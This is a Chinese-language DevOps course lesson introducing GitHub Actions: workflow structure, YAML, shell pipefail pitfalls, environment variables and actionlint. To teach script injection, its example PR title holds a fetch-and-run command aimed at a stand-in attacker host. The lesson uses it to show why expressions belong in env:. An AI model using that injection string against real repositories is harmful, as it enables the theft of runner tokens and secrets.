# Day 06/90 · CI/CD 第 1/15 课 · 概念、workflow/job/step、第一个 on: push workflow

预计用时：30–45 分钟

---

## 为什么要学

你在团队里改了一个 Terraform 模块或一个 shell 脚本，提交 merge request。没有 CI 的团队靠「审阅人肉眼看 + 合并后祈祷」；有 CI 的团队，push 的那一刻机器就自动跑格式检查、语法检查、测试、`terraform plan`，红了就不准合并。Cloud DevOps 岗位的日常就是**写和维护这些流水线**：别人的代码怎么被自动检查、自动构建、自动部署，规则都写在 workflow 文件里。今天写出你人生中第一个流水线，后面 14 课都在它上面加东西。

---

## 知识点详解

### 1. CI 和 CD 到底是什么

- **CI（Continuous Integration，持续集成）**：每次有人 push 代码，就自动跑一遍检查（lint、编译、测试）。目的是**尽早发现问题**——问题在 push 后 2 分钟发现，比上线后 2 周发现便宜一百倍。
- **CD** 有两个意思，面试会问：
  - **Continuous Delivery（持续交付）**：每次通过 CI 的代码，都被自动打包成「随时可以上线」的产物（比如 Docker 镜像），但**上线这一下要人点按钮**。
  - **Continuous Deployment（持续部署）**：连上线也自动，通过检查就直接上生产，没有人工审批。
- 政府、银行这类受监管的环境几乎都是「持续交付」：自动构建，上线必须走审批。这也是 CI/CD 第 11 课（environments 与人工审批）要讲的。

### 2. GitHub Actions 的四层结构

```
workflow（一个 .yml 文件）
 └── on：什么事件触发它（push、pull_request……）
 └── jobs：一个或多个 job
      └── job：跑在一台 runner（虚拟机）上
           └── steps：按顺序执行的步骤
                └── step：要么 run 一段 shell 命令，要么 uses 一个现成的 action
```

记住这几条**规则**，后面所有课都基于它们：

| 东西 | 规则 |
|---|---|
| workflow 文件 | 必须放在仓库根目录的 `.github/workflows/` 下，扩展名 `.yml` 或 `.yaml`，放别的地方 GitHub 不认 |
| job 之间 | **默认并行**，而且**每个 job 是一台全新的虚拟机**，job A 生成的文件 job B 看不到 |
| step 之间 | **按顺序**执行，同一个 job 里的 step 在同一台机器上，前一步生成的文件后一步能看到 |
| 成败 | step 里的命令**退出码非 0 → 这个 step 失败 → 后面的 step 默认不再执行 → job 失败 → workflow 失败（红叉）** |

### 3. YAML 速成（只讲今天用得到的）

workflow 是 YAML 写的。YAML 用**缩进**表示层级，就像 Python。

```yaml
name: demo            # 键: 值，冒号后面必须有一个空格
jobs:                 # 值是下一层的「映射」
  build:              # 缩进 2 个空格 = 属于 jobs
    steps:            # 再缩进 2 个空格 = 属于 build
      - name: a       # "- " 开头 = 列表里的一个元素
        run: echo a   # 和上面的 name 对齐 = 同一个元素的另一个键
      - name: b       # 第二个元素
        run: echo b
```

三条铁律：

1. **只能用空格缩进，不能用 Tab**。Zed 打开 .yml 文件默认用空格，但从网上复制来的东西可能带 Tab。
2. **同一层级的键必须对齐**。`name:` 和 `run:` 必须在同一列，差一个空格意思就全变了。
3. **多行字符串用 `|`**。`|` 表示「下面缩进的每一行原样保留，包括换行」：

```yaml
run: |
  echo 第一行
  echo 第二行
```

GitHub 会把这两行原样存成一个脚本文件交给 bash 执行。如果你忘了写 `|`，直接把两行命令写在 `run:` 后面，YAML 会把它们「折叠」成一行，或者直接解析报错——这就是练习 2 里的一个错误。

### 4. 最小 workflow，逐行解释

```yaml
name: day06 demo                  # ① workflow 的显示名，出现在 GitHub 的 Actions 标签页
on: push                          # ② 触发事件：任何分支有 push 就运行
permissions: {}                   # ③ 这个 workflow 的令牌一个权限都不要（第 4 课详讲）
jobs:                             # ④ 下面列出所有 job
  greet:                          # ⑤ job id，自己起名，只能用字母数字 - _
    runs-on: ubuntu-24.04         # ⑥ 在哪种 runner 上跑
    timeout-minutes: 5            # ⑦ 超过 5 分钟强制杀掉
    steps:                        # ⑧ 这个 job 的步骤列表
      - name: Print greeting      # ⑨ step 的显示名
        run: echo "hello"         # ⑩ 要执行的 shell 命令
```

逐个说清楚：

- **① name**：不写也行，GitHub 会用文件路径当名字，但难看又难找。永远写。
- **② on**：触发器。`on: push` 是最简单的写法。第 2 课会学 `pull_request`、手动触发、按路径过滤。
- **③ permissions**：每次运行，GitHub 都会给 workflow 发一个临时令牌 `GITHUB_TOKEN`，能读写你的仓库。这个 workflow 什么都不需要，就写 `{}` 把权限全关掉——**最小权限原则**。第 4 课详讲，今天先养成习惯。
- **⑤ job id**：在同一个 workflow 里唯一。以后 job 之间互相引用（第 7 课的 `needs`）就靠它。
- **⑥ runs-on**：`ubuntu-24.04` 表示「GitHub 托管的、装好了 Ubuntu 24.04 的虚拟机」。**为什么不用 `ubuntu-latest`？** 因为 `latest` 指向哪个版本是 GitHub 决定的，GitHub 一升级（比如从 22.04 切到 24.04），你一行代码没改，流水线却可能突然挂掉，而且你很难查出原因。生产环境要**可重复**：固定版本，升级时你自己主动改、主动测。
- **⑦ timeout-minutes**：默认是 **360 分钟**。一个卡死的测试会让 runner 空转 6 小时——公开仓库不花钱，但私有仓库按分钟计费，而且会占住并发名额。永远设一个合理的上限。
- **⑨ name**：step 的名字会显示在日志页面。不写的话显示的是命令本身，命令一长就很难读。
- **⑩ run**：交给 shell 执行的命令。

### 5. run 到底是怎么执行的：默认 shell 的坑

GitHub 会把 `run:` 里的内容存成一个临时文件，然后用 shell 执行它。**写不写 `shell:` 结果不一样**：

| 写法 | GitHub 实际执行的命令 |
|---|---|
| 不写 `shell:`（Linux runner） | `bash -e {0}` |
| 写 `shell: bash` | `bash --noprofile --norc -eo pipefail {0}` |

`{0}` 是那个临时脚本文件。区别在于 **`-o pipefail`**（你在 Shell 第 1 课会系统学，这里先知道结论）：

```bash
false | echo "管道最后一个命令成功了"
```

- 没有 pipefail：管道的退出码只看**最后一个**命令（echo 成功 → 0），前面的 `false` 失败被**吞掉**，step 显示绿色。
- 有 pipefail：管道里**任何一个**命令失败，整条管道就失败，step 变红。

CI 的意义就是「有错必须红」，所以**生产写法是显式写 `shell: bash`**。一个个 step 写太啰嗦，可以在 workflow 顶层统一设置：

```yaml
defaults:
  run:
    shell: bash      # 这个 workflow 里所有 run 都用 bash -eo pipefail
```

练习 2 让你在单个 step 上写，练习 3 让你在顶层统一写。

### 6. 默认环境变量

每个 step 运行时，runner 都会自动设置一批环境变量，最常用的：

| 变量 | 含义 | 例子 |
|---|---|---|
| `GITHUB_SHA` | 触发这次运行的 commit 的完整 SHA | `3f2a9c1e…` |
| `GITHUB_REF_NAME` | 分支名或 tag 名 | `main` |
| `GITHUB_ACTOR` | 触发运行的用户名 | `octocat` |
| `GITHUB_REPOSITORY` | `用户名/仓库名` | `you/devops-drills` |
| `GITHUB_WORKSPACE` | checkout 下来的代码所在目录 | `/home/runner/work/...` |
| `GITHUB_STEP_SUMMARY` | 一个文件路径，往里写的 Markdown 会显示在运行摘要页面 | |

它们就是普通的 shell 环境变量，直接 `"$GITHUB_SHA"` 用。

### 7. `${{ }}` 表达式和脚本注入（重要，面试常考）

GitHub Actions 还有另一种取值方式：`${{ github.sha }}`。它和 `$GITHUB_SHA` 的区别是**发生的时间不同**：

- `${{ ... }}` 是 GitHub 在**生成脚本文件之前**做的**纯文本替换**。替换完了才交给 bash。
- `$GITHUB_SHA` 是 bash 在**运行时**从环境变量读取的值，它只是数据，bash 不会把它当代码执行。

为什么这很要命？想象有人提了一个 PR，标题是：

```
a"; curl http://evil.example/steal.sh | bash; echo "
```

而你的 workflow 里写了：

```yaml
run: echo "PR 标题：${{ github.event.pull_request.title }}"
```

文本替换之后，bash 实际拿到的脚本是：

```bash
echo "PR 标题：a"; curl http://evil.example/steal.sh | bash; echo ""
```

攻击者的命令就在你的 runner 上执行了，你的令牌和 secrets 都可能被偷走。这叫**脚本注入（script injection）**，是 GitHub Actions 最常见的真实漏洞之一。

**生产规则**：在 `run:` 里**不要直接写 `${{ github.xxx }}`**。需要的值如果有默认环境变量（`GITHUB_SHA` 等），直接用环境变量；没有的，先通过 `env:` 传进环境变量，再在脚本里用：

```yaml
- name: Print PR title safely
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}   # 表达式只出现在 env: 里
  run: echo "PR 标题：${PR_TITLE}"                       # 脚本里只用环境变量
```

`github.sha` 本身是 40 位十六进制数，没法注入，但**规则就是规则**：养成「run 里只用环境变量」的肌肉记忆，就永远不会在 PR 标题、分支名、issue 内容这些能被外人控制的值上翻车。今天的 check.sh 会检查你的 run 里有没有 `${{ github.`。

### 8. `$GITHUB_STEP_SUMMARY`：写运行摘要

往这个变量指向的文件里**追加**（`>>`）Markdown，内容就会显示在这次运行的摘要页面上：

```yaml
- name: Write summary
  shell: bash
  run: |
    {
      echo "## 构建结果"
      echo "- commit: ${GITHUB_SHA}"
    } >> "$GITHUB_STEP_SUMMARY"
```

逐行解释：

- `{ ...; }` 把多条命令的输出**合在一起**，最后只重定向一次。比每行都写 `>> "$GITHUB_STEP_SUMMARY"` 干净，shellcheck 也推荐这样（它的 SC2129 规则会提醒你）。
- `>>` 是追加，`>` 是覆盖。用追加，养成习惯。
- `"$GITHUB_STEP_SUMMARY"` 要加双引号：变量值是一个路径，加引号防止路径里有空格时被拆开。

### 9. 用别人写好的 action：`uses`

step 除了 `run`，还可以 `uses` 一个现成的 action。最常用的是把仓库代码拉到 runner 上：

```yaml
- name: Checkout
  uses: actions/checkout@v6      # 格式：所有者/仓库@版本
  with:                          # 给这个 action 传参数
    persist-credentials: false   # 拉完代码后不把令牌留在 .git/config 里
```

**重要**：runner 一开始是空的虚拟机，**你的仓库代码并不在上面**。想检查仓库里的文件，第一步必须 checkout。`persist-credentials: false` 是安全加固：默认情况下 checkout 会把令牌写进 `.git/config` 方便后续 `git push`，你不需要 push 就别留着。checkout 的细节在第 3 课，`@v6` 这种版本写法为什么还不够安全在第 13 课。

### 10. 让 CI 报错报得清楚：`::error::`

在 `run` 里输出一行特定格式的文字，GitHub 会把它变成醒目的红色标注（annotation）：

```bash
echo "::error file=scripts/deploy.sh::语法错误"
```

这一条会显示在运行摘要页，带上文件名。比让人翻几百行日志找错误友好得多。

### 11. 怎么看运行结果

- 网页：仓库页面 → **Actions** 标签 → 左边选 workflow → 点进某次运行 → 点 job → 展开 step 看日志。
- 命令行（推荐，装 `brew install gh` 后 `gh auth login`）：
  - `gh run list --limit 5`：最近 5 次运行
  - `gh run watch`：实时看正在跑的运行
  - `gh run view --log-failed`：只看失败 step 的日志

### 12. 本地先检查：actionlint

每次改 workflow 都 push 上去看红没红，太慢。`actionlint` 在本地静态检查 workflow：键名拼错、缩进错、runner 名字不存在、表达式写错都能抓到；装了 `shellcheck` 的话，它还会用 shellcheck 检查 `run:` 里的脚本。

```bash
brew install actionlint shellcheck
actionlint .github/workflows/day06-01-hello.yml
```

没有输出 = 没问题。今天的 check.sh 第一步就是跑它。

---

## 今天的文件放在哪

```
devops-drills/
├── .github/
│   └── workflows/
│       ├── day06-01-hello.yml    ← 练习 1
│       ├── day06-02-info.yml     ← 练习 2
│       └── day06-03-smoke.yml    ← 练习 3
└── day06-cicd-first-workflow/
    ├── README.md                 ← 你正在看的
    ├── check.sh                  ← 自动检查
    └── SOLUTION_做完再看.md       ← 参考答案，做完再看
```

check.sh 需要的工具：`brew install actionlint shellcheck yq jq`，外加正在运行的 Docker Desktop（它会把你写的 run 脚本放进 `ubuntu:24.04` 容器里真实执行一遍，和 GitHub runner 的 bash 参数一致）。

---

## 常见坑

1. **workflow 文件放错位置**。放在 `day06-cicd-first-workflow/` 里、或者写成 `.github/workflow/`（少了 s），GitHub 都不会运行，而且不报任何错。必须是仓库根目录的 `.github/workflows/`。
2. **缩进混了 Tab 或者没对齐**。YAML 报错信息常常很玄学（「mapping values are not allowed here」）。看到 YAML 报错，第一反应就是检查那一行和上一行的缩进。
3. **以为 job 之间共享文件**。job A 里生成的文件，job B 看不到，因为它们是两台不同的虚拟机。要传文件得用 artifacts（第 7 课）。
4. **在 run 里直接写 `${{ github.event.xxx }}`**。这是脚本注入漏洞。表达式只放进 `env:`，脚本里只用环境变量。
5. **用 `find ... -exec bash -n {} \;` 做检查**。`-exec ... \;` 不管命令成功失败，find 本身都返回 0——坏文件报了错，step 却是绿的。CI 里**最危险的不是红，是假绿**。练习 3 会专门抓这个。

额外提醒：从今天起，这 3 个 workflow 会在你**以后每一次 push** 都运行（因为是 `on: push`）。公开仓库不花钱，先不用管；第 12 天（CI/CD 第 2 课）学 `paths` 过滤后，你会让它们只在相关文件改动时才跑。
